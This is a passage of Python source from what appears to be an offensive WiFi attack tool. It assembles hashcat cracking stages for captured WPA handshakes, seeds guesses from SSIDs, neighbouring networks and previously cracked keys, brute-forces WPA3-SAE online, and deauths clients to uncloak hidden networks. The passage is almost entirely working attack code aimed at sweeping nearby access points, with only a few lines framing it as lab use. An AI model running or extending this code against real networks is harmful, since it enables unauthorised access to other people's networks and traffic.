    *instant* try for home WiFi, which very often uses the SSID (optionally with
    a few digits, a year, or 'wifi') as the key. Deterministic, deduplicated,
    WPA-valid (8–63 chars). These are candidate guesses fed to the real cracker,
    exactly like a wordlist line — nothing is ever reported as found unless the
    engine actually confirms it. Returns [] for a hidden/blank SSID."""
    base = (essid or "").strip()
    if not base or base == "<hidden>":
        return []

    def leet(s):
        return s.translate(str.maketrans("aAeEoOiIsS", "@@33001155"))

    roots = set()
    for b in (base, base.replace(" ", ""), base.replace(" ", "_"),
              base.replace(" ", "-")):
        if b:
            roots.update({b, b.lower(), b.upper(), b.capitalize(), b.title()})
    for r in list(roots):
        roots.add(leet(r))
    out, seen = [], set()
    for pre in _ESSID_PREFIXES:
        for r in sorted(roots):
            for suf in _ESSID_SUFFIXES:
                cand = f"{pre}{r}{suf}"
                if 8 <= len(cand) <= 63 and cand not in seen:
                    seen.add(cand)
                    out.append(cand)
                    if len(out) >= cap:
                        return out
    return out


def _pw_to_mask(pw):
    """Hashcat mask for a password's character-class shape (abc1! → ?l?l?l?d?s)."""
    out = []
    for ch in pw:
        if ch.islower():
            out.append("?l")
        elif ch.isupper():
            out.append("?u")
        elif ch.isdigit():
            out.append("?d")
        else:
            out.append("?s")
    return "".join(out)


def _potfile_masks(limit=4, max_keyspace=10 ** 11):
    """Most-productive hashcat masks LEARNED from the keys you have ACTUALLY cracked
    (the hashcat potfile). Local networks share password shapes, so trying those
    shapes early recovers more, faster — and the pipeline gets smarter the more you
    use it. Pure statistics over real recoveries; returns [] until there are enough
    samples, and each mask is keyspace-capped so a huge shape can never stall."""
    pot = _potfile_path()
    if not (pot and os.path.exists(pot)):
        return []
    from collections import Counter
    counts, n = Counter(), 0
    try:
        with open(pot, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                _e, pw = _parse_potline(ln.strip())
                if pw and 8 <= len(pw) <= 20:
                    counts[_pw_to_mask(pw)] += 1
                    n += 1
    except OSError:
        return []
    if n < 5:                      # too few samples to generalize honestly
        return []
    out = []
    for mask, _cnt in counts.most_common(20):
        ks = _mask_keyspace(["-a", "3", mask])
        if ks and ks <= max_keyspace:
            out.append(mask)
        if len(out) >= limit:
            break
    return out


def _adaptive_seeds(limit=50000):
    """ADAPTIVE LEARNING: turn keys you've ALREADY cracked into fresh candidates.
    Local networks reuse patterns (a street with a 'River' theme, a season+year
    template), so every recovered PSK makes the next crack likelier. Reads the
    hashcat potfile and returns: the exact cracked PSKs (a neighbour may literally
    reuse one), their base words with trailing digits/specials stripped, and those
    bases recombined with every digit/symbol tail seen across your cracks. Pure
    statistics over REAL recoveries — returns [] until there are samples, invents
    nothing, and every candidate is still confirmed by the cracker."""
    pot = _potfile_path()
    if not (pot and os.path.exists(pot)):
        return []
    psks, bases, tails = [], set(), set()
    try:
        with open(pot, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                _e, pw = _parse_potline(ln.strip())
                if not pw or not (8 <= len(pw) <= 63):
                    continue
                psks.append(pw)
                m = re.match(r"^(.*?[A-Za-z])([0-9][0-9A-Za-z\W]*)$", pw)
                if m and m.group(1):
                    tails.add(m.group(2))
                base = re.sub(r"[0-9\W]+$", "", pw)
                if base:
                    bases.add(base)
    except OSError:
        return []
    if not psks:
        return []
    out = list(dict.fromkeys(psks))            # exact reuse first — highest yield
    for b in sorted(bases):
        for t in sorted(tails):
            cand = b + t
            if 8 <= len(cand) <= 63:
                out.append(cand)
                if len(out) >= limit:
                    return list(dict.fromkeys(out))[:limit]
    return list(dict.fromkeys(out))[:limit]


def _external_keygen_candidates(workdir, essid, bssid):
    """Run an installed vendor default-WPA keygen for this AP and return its
    candidate keys as a wordlist path (cracker-verified, so a wrong guess just
    doesn't crack — nothing is reported found unless hashcat confirms).

    Uses `routerkeygen-cli <SSID> <MAC>` (github.com/routerkeygen/routerkeygenPC —
    one maintained tool covering Thomson/SpeedTouch, WLAN_/Jazztel, Huawei, Eircom,
    Discus and many more), else `upc_keys` (github.com/blasty/upc_keys) for
    UPC#######. Both have verified CLIs. Runs ONLY when a tool is installed, so it's
    a no-op (None) otherwise — never fakes a key, and the cracker confirms any hit."""
    e = (essid or "").strip()
    if not e:
        return None
    hexb = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")
    mac = ":".join(hexb[i:i + 2] for i in range(0, 12, 2)) if len(hexb) == 12 else ""
    raw = ""
    try:
        if shutil.which("routerkeygen-cli") and mac:
            raw = capture(["routerkeygen-cli", e, mac], timeout=120)
        elif re.fullmatch(r"UPC\d{7}", e) and shutil.which("upc_keys"):
            out = capture(["upc_keys", e, "24"], timeout=120)
            raw = "\n".join(re.findall(r"(?:WPA2?|->)\s*[: ]?\s*(\S+)", out)) or out
    except (OSError, ValueError):
        return None
    if not raw:
        return None
    # Pull plausible WPA keys out of the tool's output (one token per line, no
    # spaces, 8–63 chars) — headers/labels are ignored.
    cand = []
    for ln in raw.splitlines():
        tok = ln.strip()
        if " " in tok:                     # grab a key-looking token from a label line
            parts = [p for p in tok.split() if 8 <= len(p) <= 63]
            tok = parts[-1] if parts else ""
        if 8 <= len(tok) <= 63 and not tok.endswith(":"):
            cand.append(tok)
    return _write_tmp_wordlist(workdir, "_extkeygen.txt", cand) if cand else None


def _test_vault_path(state):
    """Path to the LAB test-vault: passphrases YOU set on your own test networks,
    tried FIRST so a rotated/random test PSK is recovered instantly — proving the
    whole capture→crack chain end-to-end. It is a lab aid for networks you control,
    not a way to crack unknown keys (a real random PSK you didn't record is still
    uncrackable by design)."""
    return os.path.join(state.get("workdir", "."), "_test_vault.txt")


def _test_vault_psks(state):
    """Current lab test PSKs (deduped, WPA-valid). [] if none."""
    p = _test_vault_path(state)
    out = []
    try:
        with open(p, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                w = ln.strip()
                if 8 <= len(w) <= 63:
                    out.append(w)
    except OSError:
        pass
    return list(dict.fromkeys(out))


def _build_crack_stages(state, essids, bssids):
    """Build the best-first hashcat stage list ONCE, for one target OR a whole map.

    `essids`/`bssids` are every target in this run, so the instant high-yield seed
    stages (name-derived guesses + ISP/vendor weak-PSK sets) cover them all. Shared
    by single-target smart_crack and the batched crack-all so BOTH get the identical
    full pipeline. Returns (stages, extras) — extras are throwaway files to delete
    when done. Nothing here cracks; it only assembles real hashcat arguments."""
    gpu = state.get("gpu", (None, ""))[0]
    rules = find_rule_files(state["workdir"])
    rule1 = rules[0] if rules else None
    rule2 = rules[1] if len(rules) > 1 else None
    forge = _latest_forge(state["workdir"])
    ranked = find_wordlists()
    quick = _best_wordlist(state, ranked)
    big = _big_wordlist(state, ranked)
    if big and quick and os.path.abspath(big) == os.path.abspath(quick):
        big = None
    primary_bssid = next((b for b in bssids if b), "")
    vendor = oui_vendor(primary_bssid) if primary_bssid else ""
    vlabel = f" [{vendor.split()[0]}]" if vendor else ""

    def wl_name(p):
        return os.path.basename(p) if p else "?"

    HEX = ["-1", "?dABCDEF"]
    stages, extras = [], []
    # Stage -1: LAB test-vault — passphrases you set on your own test networks,
    # tried FIRST so a rotated/random test PSK is recovered instantly (lab proof
    # of the chain; not a crack of unknown keys). Instant, tiny.
    vault = _test_vault_path(state)
    if os.path.exists(vault) and os.path.getsize(vault) > 0:
        stages.append(("lab test-vault (your test PSKs, tried first)",
                       ["-a", "0", vault]))
    # Stage 0: name-derived guesses across EVERY target ESSID — instant, tiny, and
    # the single most likely hit for home WiFi (SSID + digits/year/'wifi').
    seeds = []
    for e in essids:
        seeds.extend(essid_candidates(e))
    seeds = list(dict.fromkeys(seeds))
    if seeds:
        sf = _write_tmp_wordlist(state["workdir"], "_essid_seed.txt", seeds)
        if sf:
            stages.append((f"name-derived guesses ({len(seeds)}, instant)",
                           ["-a", "0", sf]))
            extras.append(sf)
    # Keyboard-walk patterns (qwerty / 1q2w3e4r / 1qaz2wsx …) — instant, high-yield.
    kbf = _write_tmp_wordlist(state["workdir"], "_kbwalk.txt", _keyboard_walks())
    if kbf:
        stages.append(("keyboard-walk patterns (instant)", ["-a", "0", kbf]))
        extras.append(kbf)
    # Adaptive learning: candidates derived from keys YOU'VE already cracked here
    # (exact reuse + base×tail recombinations). Early because local nets reuse
    # patterns — the pipeline gets sharper with every recovery. Empty until there
    # are samples in the potfile.
    adapt = _adaptive_seeds()
    if adapt:
        af = _write_tmp_wordlist(state["workdir"], "_adaptive.txt", adapt)
        if af:
            stages.append((f"adaptive: your cracked patterns ({len(adapt):,})",
                           ["-a", "0", af]))
            extras.append(af)
    # WiFi-intel cross-seed: the NAME-WORDS of every other AP on the map, applied
    # to THIS target with common tails. People on a block reuse themes/words, so a
    # neighbour's SSID word is a real candidate here. In-memory + capped = instant.
    intel = []
    for a in state.get("aps", []):
        e = (a.get("essid") or "").strip()
        if e and e != "<hidden>":
            intel += re.findall(r"[A-Za-z][A-Za-z0-9]{2,}", e)
    intel = list(dict.fromkeys(intel))
    if intel:
        tails = ["", "1", "12", "123", "1234", "!", "01", "123!",
                 "2023", "2024", "2025", "2026", "00", "007"]
        seeds2 = [w + t for w in intel[:3000] for t in tails
                  if 8 <= len(w + t) <= 63]
        wf = _write_tmp_wordlist(state["workdir"], "_wifi_intel.txt",
                                 seeds2[:300000])
        if wf:
            stages.append((f"WiFi-intel cross-seed ({len(seeds2):,}, from the air)",
                           ["-a", "0", wf]))
            extras.append(wf)
    # ISP/vendor weak-default PSKs for EVERY target (hcxpsktool: Spectrum / Altice /
    # Netgear / ASUS / digit-10 / US+EU dates / WPS keys), unioned + deduped.
    psk_seen = set()
    for e, b in zip(essids, bssids):
        if not e or len(psk_seen) > 1_500_000:
            continue
        w = hcx_psk_candidates(state["workdir"], e, b)
        if not w:
            continue
        try:
            with open(w, encoding="utf-8", errors="ignore") as fh:
                for ln in fh:
                    ln = ln.strip()
                    if ln:
                        psk_seen.add(ln)
        except OSError:
            pass
        try:
            os.remove(w)
        except OSError:
            pass
    if psk_seen:
        pf = _write_tmp_wordlist(state["workdir"], "_isp_psk.txt", list(psk_seen))
        if pf:
            stages.append((f"ISP/vendor weak-PSK set ({len(psk_seen):,})",
                           ["-a", "0", pf]))
            extras.append(pf)
    # External vendor keygens (UPC/Thomson/Movistar) — only when the real tool is
    # installed AND an SSID matches; inert otherwise (never fakes a key).
    ext_seen = set()
    for e, b in zip(essids, bssids):
        kf = _external_keygen_candidates(state["workdir"], e, b)
        if not kf:
            continue
        try:
            with open(kf, encoding="utf-8", errors="ignore") as fh:
                ext_seen.update(ln.strip() for ln in fh if ln.strip())
        except OSError:
            pass
    if ext_seen:
        ef = _write_tmp_wordlist(state["workdir"], "_extkeygen_all.txt",
                                 list(ext_seen))
        if ef:
            stages.append((f"external vendor keygen ({len(ext_seen):,})",
                           ["-a", "0", ef]))
            extras.append(ef)
    # Masks LEARNED from your own cracked keys (local password shapes) — GPU only,
    # keyspace-capped. Tried early because they reflect what really works here.
    if gpu is not False:
        for mk in _potfile_masks():
            stages.append((f"learned mask {mk} (from your cracks)",
                           ["-a", "3", mk, "-O"]))
    if forge:
        stages.append(("profile list (targeted)", ["-a", "0", forge]))
    if forge and rule1:
        stages.append((f"profile × {wl_name(rule1)}",
                       ["-a", "0", forge, "-r", rule1]))
    if quick:
        stages.append((f"{wl_name(quick)} (quick)", ["-a", "0", quick]))
    if quick and rule1:
        stages.append((f"{wl_name(quick)} × {wl_name(rule1)}",
                       ["-a", "0", quick, "-r", rule1]))
    # Vendor-prioritized default-key FORMAT, for OUIs of router/ONT builders with
    # a WELL-DOCUMENTED factory-default WPA-key shape (e.g. several Huawei/ZTE/
    # Sagemcom-built ISP ONTs ship 8-digit-numeric defaults; several Technicolor/
    # Thomson/Pirelli gateways ship 10-char upper-hex defaults). This never claims
    # the AP still has its factory key — it only tries the matching mask FIRST,
    # honestly labeled; the same generic masks still run below for every target.
    vfmt = _vendor_mask_hint(vendor)
    if gpu is not False and vfmt:
        vkind, vmask = vfmt
        if vkind == "digits8":
            stages.append((f"8-digit keys{vlabel} — documented ISP-default format, tried first",
                           ["-a", "3", vmask, "-O"]))
        elif vkind == "hex10":
            stages.append((f"10 upper-hex keys{vlabel} — documented ISP-default format, tried first",
                           ["-a", "3", *HEX, "?1" * 10, "-O"]))
    if gpu is not False:
        stages.append(("8-digit default keys  (?d×8)",
                       ["-a", "3", "?d" * 8, "-O"]))
        stages.append((f"8 upper-hex default keys{vlabel}",
                       ["-a", "3", *HEX, "?1" * 8, "-O"]))
    if big:
        stages.append((f"{wl_name(big)} (deep)", ["-a", "0", big]))
    if gpu is not False:
        stages.append((f"10 upper-hex default keys{vlabel}",
                       ["-a", "3", *HEX, "?1" * 10, "-O"]))
    if big and rule1:
        stages.append((f"{wl_name(big)} × {wl_name(rule1)}",
                       ["-a", "0", big, "-r", rule1]))
    if gpu is not False:
        stages.append(("9-digit keys", ["-a", "3", "?d" * 9, "-O"]))
        stages.append(("10-digit / phone keys", ["-a", "3", "?d" * 10, "-O"]))
        stages.append(("US phone (1 + 10 digits)",
                       ["-a", "3", "1" + "?d" * 10, "-O"]))
        stages.append(("dates MMDD + 19xx", ["-a", "3", "?d?d?d?d19?d?d", "-O"]))
        stages.append(("dates MMDD + 20xx", ["-a", "3", "?d?d?d?d20?d?d", "-O"]))
    if gpu is not False and quick and kbf:
        stages.append((f"combinator {wl_name(quick)} + kbwalk",
                       ["-a", "1", quick, kbf]))
    if big and rule2:
        stages.append((f"{wl_name(big)} × {wl_name(rule2)}",
                       ["-a", "0", big, "-r", rule2]))
    elif quick and rule2 and not big:
        stages.append((f"{wl_name(quick)} × {wl_name(rule2)}",
                       ["-a", "0", quick, "-r", rule2]))
    return stages, extras


def smart_crack(state, cap):
    """Run the staged best-first crack pipeline against a capture."""
    tools = state["tools"]
    if not cap or not os.path.exists(cap):
        warn("no capture to crack")
        return

    # Without hashcat+hcxtools we can't do the GPU pipeline — fall back to a
    # quick aircrack-ng pass on the best wordlists so the feature still works.
    if not (tools["hashcat"] and tools["hcxpcapngtool"]):
        info("hashcat + hcxtools not both present — quick aircrack-ng pass")
        quick = [p for p, _ in crack_set("quick")]
        # Prepend the name-derived guesses (instant, highest-yield for home WiFi)
        # so they're tried even on the hashcat-less CPU fallback.
        seeds = essid_candidates(_cap_essid(cap))
        wl = list(quick)
        if seeds:
            seedf = os.path.join(state["workdir"], "_essid_seed.txt")
            try:
                with open(seedf, "w", encoding="utf-8") as fh:
                    fh.write("\n".join(seeds) + "\n")
                wl = [seedf] + wl
            except OSError:
                pass
        # Lab test-vault first (your own test PSKs) even on the CPU fallback.
        _vault = _test_vault_path(state)
        if os.path.exists(_vault) and os.path.getsize(_vault) > 0:
            wl = [_vault] + wl
        if wl and tools["aircrack-ng"]:
            subprocess.run(["aircrack-ng", "-w", ",".join(wl), cap])
        else:
            warn("install hashcat + hcxtools for the smart pipeline")
        return

    hc = convert_to_hc22000(cap, tools, state)
    if not hc:
        return

    already = _hc_show(hc)
    if already:
        ok("already cracked (recovered from potfile):")
        print(already)
        return

    gpu, gdesc = state.get("gpu", (None, ""))
    bssid, essid = _read_hc_meta(hc)
    vendor = oui_vendor(bssid) if bssid else ""
    stages, extras = _build_crack_stages(state, [essid] if essid else [],
                                         [bssid] if bssid else [])
    if not stages:
        warn("no wordlists or rules available to build a pipeline")
        return

    eng = f"GPU ({gdesc})" if gpu else ("CPU only" if gpu is False
                                        else "hashcat")
    tgt = f"   target: {NEON_PURPLE}{essid or '?'}{RESET}" + \
          (f" {GHOST}({vendor}){RESET}" if vendor else "")
    info(f"engine: {BOLD}{eng}{RESET}   {len(stages)} stage(s) queued{tgt}")
    if gpu is False:
        warn("no GPU detected — mask/brute stages skipped (too slow on CPU)")

    # Brain: skip candidates already tried in earlier runs (speed-up). Opt-in via
    # Settings/Crack Lab; silently no-ops if the server can't start.
    if state.get("hc_brain") and gpu is not False and _brain_start():
        info("hashcat brain ON — already-tried candidates will be skipped")

    # Pipeline-level resume: stage names this exact capture already ran to
    # EXHAUSTION (no crack) in an earlier, interrupted smart_crack call — so
    # re-running after a Ctrl-C/reboot skips the work already done instead of
    # redoing every earlier stage from scratch. A session name unique to THIS
    # capture (not a shared fixed name) keeps Crack Lab → 11's resume unambiguous.
    session = _crack_session_name("lancut_smart", hc)
    done = _load_stage_progress(state, hc)
    skipped_resume = 0
    try:
        for i, (name, args) in enumerate(stages, 1):
            if name in done:
                skipped_resume += 1
                continue
            # Honest ETA preview: only for heavy stages (so instant lists never
            # wait on a benchmark). Keyspace is computed from the args; speed is the
            # REAL cached hashcat -b number. A stage estimated over a year is
            # skipped (run it by hand in Crack Lab) so the pipeline never grinds.
            eta_str = ""
            ks = _attack_keyspace(args)
            if ks and ks > 5_000_000:
                spd = hc_speed(state)
                if spd:
                    etas = ks / spd
                    if etas > 86400 * 365:
                        warn(f"stage {i}/{len(stages)} {name}: est. "
                             f"{BOLD}{_fmt_eta(etas)}{RESET} on this engine "
                             f"({ks:,} candidates) — skipping (run it by hand in "
                             f"Crack Lab if you want it)")
                        continue
                    eta_str = (f"   {GHOST}≈{_fmt_eta(etas)} · {ks:,} "
                               f"candidates{RESET}")
            if skipped_resume:
                info(f"resumed: skipped {skipped_resume} stage(s) already "
                     f"exhausted in an earlier interrupted run")
                skipped_resume = 0
            t = gpu_temp()
            ttxt = f" {GHOST}· GPU {t:.0f}°C{RESET}" if t else ""
            print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}stage {i}/{len(stages)}"
                  f"{RESET}  {NEON_PURPLE}{name}{RESET}{eta_str}{ttxt}   "
                  f"{GHOST}(s=status · q=skip this stage){RESET}")
            # --session makes an interrupted stage resumable (Crack Lab → 11).
            r = subprocess.run(_hc_stage_cmd(hc, args, session))
            got = _hc_show(hc)
            if got:
                ok(f"{BOLD}{GREEN}CRACKED{RESET} — on stage {i} ({name}):")
                print(got)
                # split once: a PSK may contain ':' and must not be truncated.
                key = got.strip().splitlines()[-1].split(":", 1)[-1]
                notify("LANCUT — key cracked", f"{essid or 'target'}: {key}")
                return
            if r.returncode == 1:           # exhausted keyspace, genuinely no match
                done.add(name)
                _save_stage_progress(state, hc, done)
        warn("not cracked by the smart pipeline — try a bigger wordlist (Crack "
             "menu → Full) or a longer mask")
    finally:
        _brain_stop()                          # tear down the brain server
        for f in extras:                       # tidy throwaway seed/psk lists
            try:
                os.remove(f)
            except OSError:
                pass


def _offer_crack(state, cap, prompt="crack it now with the smart pipeline? [Y/n]"):
    """Crack `cap` with the smart pipeline — AUTOMATICALLY (no prompt) when
    auto-crack is on, else after a [Y/n]. One place so a single setting makes every
    capture flow (PMKID, harvest, KARMA, farm) self-cracking the moment it lands."""
    if not cap:
        return
    if not (state["tools"].get("hashcat") or state["tools"].get("aircrack-ng")):
        return
    if state.get("auto_crack"):
        info("auto-crack ON — cracking this capture now …")
        smart_crack(state, cap)
        return
    if ask(prompt, default="y").lower().startswith("y"):
        smart_crack(state, cap)


def _crack_hc(state, hc, essid="", bssid=""):
    """Run the best-first pipeline on an ALREADY-converted hashcat 22000 file (e.g.
    hostapd-mana's mana_wpaout, or a merged harvest). Same stages as smart_crack,
    minus the .cap→.hc22000 conversion. Honest: reports only a real potfile hit."""
    if not (state["tools"].get("hashcat") and hc and os.path.exists(hc)
            and os.path.getsize(hc) > 0):
        warn("nothing to crack (empty or no hashcat).")
        return
    if _hc_show(hc):
        ok("already cracked (from potfile):")
        print(_hc_show(hc))
        return
    if state.get("hc_brain"):
        _brain_start()
    stages, extras = _build_crack_stages(state, [essid] if essid else [],
                                         [bssid] if bssid else [])
    session = _crack_session_name("lancut_mana", hc)
    done = _load_stage_progress(state, hc)
    skipped_resume = 0
    try:
        for i, (name, args) in enumerate(stages, 1):
            if name in done:
                skipped_resume += 1
                continue
            if skipped_resume:
                info(f"resumed: skipped {skipped_resume} stage(s) already "
                     f"exhausted in an earlier interrupted run")
                skipped_resume = 0
            print(f"  {NEON_PINK}▌{RESET} stage {i}/{len(stages)} "
                  f"{NEON_PURPLE}{name}{RESET}")
            r = subprocess.run(_hc_stage_cmd(hc, args, session))
            got = _hc_show(hc)
            if got:
                ok(f"{BOLD}{GREEN}CRACKED{RESET} on stage {i} ({name}):")
                print(got)
                return
            if r.returncode == 1:
                done.add(name)
                _save_stage_progress(state, hc, done)
        warn("not cracked by the pipeline (bigger wordlist in Crack Lab may help)")
    finally:
        _brain_stop()
        for f in extras:
            try:
                os.remove(f)
            except OSError:
                pass


def _merge_captures_to_hc(state, caps):
    """Convert MANY captures into ONE deduped .hc22000 (hcxpcapngtool accepts many
    inputs with a single -o). Returns (path, n_unique_hashes) or (None, 0)."""
    if not state["tools"].get("hcxpcapngtool"):
        return None, 0
    pcaps = [c for c in caps if c and os.path.exists(c) and _looks_like_pcap(c)]
    if not pcaps:
        return None, 0
    merged = os.path.join(state["workdir"], "_crackall_merged.hc22000")
    try:
        subprocess.run(["hcxpcapngtool", "-o", merged, *pcaps],
                       capture_output=True, text=True, timeout=600)
    except subprocess.TimeoutExpired:
        warn("hcxpcapngtool timed out merging captures — skipped")
        return None, 0
    if not (os.path.exists(merged) and os.path.getsize(merged) > 0):
        return None, 0
    lines, seen = [], set()
    with open(merged, encoding="utf-8", errors="ignore") as fh:
        for ln in fh:
            ln = ln.strip()
            if ln and ln not in seen:
                seen.add(ln)
                lines.append(ln)
    with open(merged, "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return merged, len(lines)


def crack_all_batched(state, caps, essids, bssids):
    """Crack MANY targets in ONE hashcat pipeline instead of looping per target.

    Every capture is merged into a single 22000 file and the best-first stages run
    once over the whole set: hashcat keeps the GPU warm, the instant seed/ISP/mask
    stages run ONCE (not N×), already-cracked hashes drop out via the potfile, and
    the pipeline stops the moment every target is recovered. Strictly not slower
    than per-target and far less overhead — the efficient way to sweep a map.
    Returns {bssid_hex: key} for everything really recovered (potfile only) —
    keyed by BSSID so a key is never attributed to the wrong same-named AP."""
    tools = state["tools"]
    if not (tools.get("hashcat") and tools.get("hcxpcapngtool")):
        for cap in caps:                       # CPU fallback: no multi-hash gain
            smart_crack(state, cap)
        return {}
    hc, n = _merge_captures_to_hc(state, caps)
    if not hc or not n:
        warn("no crackable hashes (handshake/PMKID) in those captures")
        return {}
    info(f"merged {len(caps)} capture(s) → {BOLD}{n}{RESET} unique hash(es) in ONE "
         f"file — cracking all at once on {BOLD}{hc_device_desc(state)}{RESET}")
    # Early-stop by distinct AP (BSSID), not by hash-line count: one AP can
    # contribute BOTH a PMKID and a handshake (2 hashes) yet crack as one key, so
    # counting lines would never reach 0 even after every AP is done. Count the
    # real target BSSIDs in the merged file and stop when all are in the potfile.
    target_b = set()
    try:
        with open(hc, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                b = _potline_bssid(ln)
                if b:
                    target_b.add(b)
    except OSError:
        pass
    stages, extras = _build_crack_stages(state, essids, bssids)
    if not stages:
        warn("no wordlists/rules to build a pipeline")
        return {}
    if state.get("hc_brain") and _brain_start():
        info("hashcat brain ON — candidates tried earlier are skipped")
    try:
        for i, (name, args) in enumerate(stages, 1):
            cracked_b = {b for b in (_potline_bssid(ln)
                                     for ln in _hc_show(hc).splitlines()) if b}
            remaining = (len(target_b - cracked_b) if target_b
                         else n - len(cracked_b))
            if remaining <= 0:
                ok("every target cracked — stopping the pipeline early")
                break
            eta_str = ""
            ks = _attack_keyspace(args)
            if ks and ks > 5_000_000:
                spd = hc_speed(state)
                if spd:
                    etas = ks / spd
                    if etas > 86400 * 365:
                        warn(f"stage {i}/{len(stages)} {name}: est. "
                             f"{BOLD}{_fmt_eta(etas)}{RESET} — skipping (Crack Lab "
                             f"can run it by hand)")
                        continue
                    eta_str = f"   {GHOST}≈{_fmt_eta(etas)}{RESET}"
            t = gpu_temp()
            ttxt = f" · GPU {t:.0f}°C" if t else ""
            print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}stage {i}/{len(stages)}"
                  f"{RESET} {NEON_PURPLE}{name}{RESET}{eta_str}  "
                  f"{GHOST}{remaining} target(s) left{ttxt}{RESET}")
            subprocess.run(_hc_stage_cmd(hc, args, "lancut_all", workload="4"))
    except KeyboardInterrupt:
        warn("batched crack interrupted — the potfile keeps what already cracked")
    finally:
        _brain_stop()
        for f in extras:
            try:
                os.remove(f)
            except OSError:
                pass
    # Attribute every recovered key to its exact AP by BSSID (the hashline's AP
    # MAC) — NEVER by ESSID, so two APs sharing a name can't inherit each other's
    # password. Keyed by bare-hex BSSID; callers look up by the target's BSSID.
    recovered = {}
    for ln in _hc_show(hc).splitlines():
        _e, pw = _parse_potline(ln)
        b = _potline_bssid(ln)
        if pw and b:
            recovered[b] = pw
    if recovered:
        notify("LANCUT — batched crack",
               f"recovered {len(recovered)}/{n} key(s)")
    return recovered


def do_smartcrack(state):
    """Pick a capture and run the smart best-first pipeline — or drop to a manual
    wordlist pass if you'd rather drive it yourself."""
    if ask("crack: [a]uto smart pipeline or [m]anual wordlists?",
           default="a").strip().lower().startswith("m"):
        do_crack(state)        # manual wordlist picker
        return
    cap = pick_capture(state["workdir"])
    if not cap:
        ask("press Enter to return to the panel", default="")
        return
    smart_crack(state, cap)
    ask("press Enter to return to the panel", default="")


def wpa3_sae_online(state, ap):
    """ONLINE WPA3-SAE dictionary — the only PSK attack on PURE WPA3/SAE, which has
    NO offline-crackable 4-way or PMKID. It attempts the REAL SAE handshake with
    each candidate (connect_real → nmcli, which negotiates SAE) and succeeds ONLY
    on a genuine association — never a fabricated result (no-fake). SLOW and LOUD:
    one full SAE handshake per guess, and most APs rate-limit after a few, so it
    runs a SHORT, high-yield list (network-name guesses + common passwords),
    bounded by a cap you set. Uses an NM-managed station radio to associate (your
    monitor-mode injector is untouched); needs nmcli + the real ESSID. Returns the
    recovered password on success, else None."""
    essid = ap.get("essid")
    if not essid or essid in ("<hidden>", "(null)", ""):
        warn("online SAE connects by network NAME — a hidden ESSID can't be "
             "targeted this way. Capture its name first, or use an evil twin.")
        return None
    if not shutil.which("nmcli"):
        warn("online SAE needs nmcli / NetworkManager to drive the SAE handshake "
             "on a managed station radio.")
        return None
    cap = ask_int("online SAE max guesses (slow — one SAE handshake each; 5-500)",
                  5, 500, default=40)
    # High-yield first: network-name-derived guesses, then common passwords from
    # the top compact wordlist. WPA2-length floor (SAE PSKs are ≥8 too).
    cands = [c for c in essid_candidates(essid) if len(c) >= 8]
    bw = _best_wordlist(state)
    if bw:
        try:
            with open(bw, encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    w = line.rstrip("\n")
                    if len(w) >= 8:
                        cands.append(w)
                    if len(cands) >= cap * 4:
                        break
        except OSError:
            pass
    seen, ordered = set(), []
    for c in cands:
        if c not in seen:
            seen.add(c)
            ordered.append(c)
        if len(ordered) >= cap:
            break
    if not ordered:
        warn("no usable candidates (need an 8+ char list).")
        return None
    rf_audit(state, "wpa3-sae-online", ap.get("bssid"), ap.get("channel"),
             detail=f"{len(ordered)} SAE guesses")
    warn(f"ONLINE WPA3-SAE on {BOLD}{essid}{RESET}: {len(ordered)} guess(es) — "
         f"loud + slow (a real SAE handshake each; APs rate-limit). "
         f"{CYAN}Ctrl-C to stop.{RESET}")
    try:
        for i, pw in enumerate(ordered, 1):
            print(f"\r  {GHOST}[{i}/{len(ordered)}] SAE try … "
                  f"{pw[:20]:<20}{RESET}", end="", flush=True)
            okc, _detail = connect_real(essid, pw, timeout=20)
            if okc:
                print()
                ok(f"{BOLD}{GREEN}WPA3-SAE KEY: {pw}{RESET} "
                   f"{GHOST}(verified by a real association){RESET}")
                save_wps_result(state["workdir"], essid, ap.get("bssid", ""),
                                "", pw)
                notify("LANCUT — WPA3-SAE key", f"{essid}: {pw}")
                return pw
    except KeyboardInterrupt:
        warn("online SAE stopped")
    print()
    info("no key from this list — WPA3-SAE resists dictionary unless the PSK is "
         "weak. An evil twin (e) that captures the key from a connecting user is "
         "usually the stronger WPA3 play.")
    return None


def attack_route(state, ap):
    """Route a target to the attack that fits its security — and uncloak a hidden
    SSID first when that unlocks the attack. Returns True if it FULLY handled the
    target (caller stops), False to let the normal capture/crack flow proceed.
      • HIDDEN SSID    → offer to reveal it first (the name unlocks name-derived
        cracking and online WPA3-SAE). Then fall through to the right attack.
      • WEP            → the IV statistical attack (wep_attack). Handled → True.
      • PURE WPA3-SAE  → no offline 4-way/PMKID; run the ONLINE SAE dictionary
        (or evil-twin). Handled → True.
      • TRANSITION     → the WPA2 4-way is still offered and IS offline-crackable;
        label the downgrade and let the normal capture path run. Returns False.
    """
    essid = ap.get("essid") or ""
    if essid in ("", "<hidden>", "(null)") and state.get("injection") is True:
        if ask("target SSID is HIDDEN — reveal it first (deauth a client to force "
               "a reconnect)? [Y/n]", default="y").lower().startswith("y"):
            reveal_hidden_essid(state, ap)
    kind = classify_security(ap)["kind"]
    if kind == "wep":
        info(f"{NEON_YELLOW}WEP{RESET} — broken by the IV statistical attack, not "
             f"handshake cracking. Flooding IVs → PTW crack.")
        wep_attack(state, ap)
        return True
    if kind == "wpa3_sae":
        info(f"{NEON_CYAN}pure WPA3-SAE{RESET} — no offline 4-way or PMKID to "
             f"crack. Running the ONLINE SAE dictionary (or use Evil Twin 'e' to "
             f"capture the key from a user).")
        wpa3_sae_online(state, ap)
        return True
    if kind == "transition":
        info(f"{NEON_YELLOW}WPA3 transition AP{RESET} — capturing the still-"
             f"offered WPA2 4-way (transition downgrade); it's offline-crackable.")
    return False


def reveal_hidden_essid(state, ap, secs=30):
    """Uncloak a hidden-SSID AP. Park airodump on the AP's channel, deauth its
    clients to force a reassociation, and read the REAL ESSID out of the probe/
    assoc that airodump then captures. Needs injection (the deauth) and at least
    one client to kick. Updates ap['essid'] in place and returns the revealed name,
    or None (honest: no client reconnected → no reveal, never guessed). Unlocking
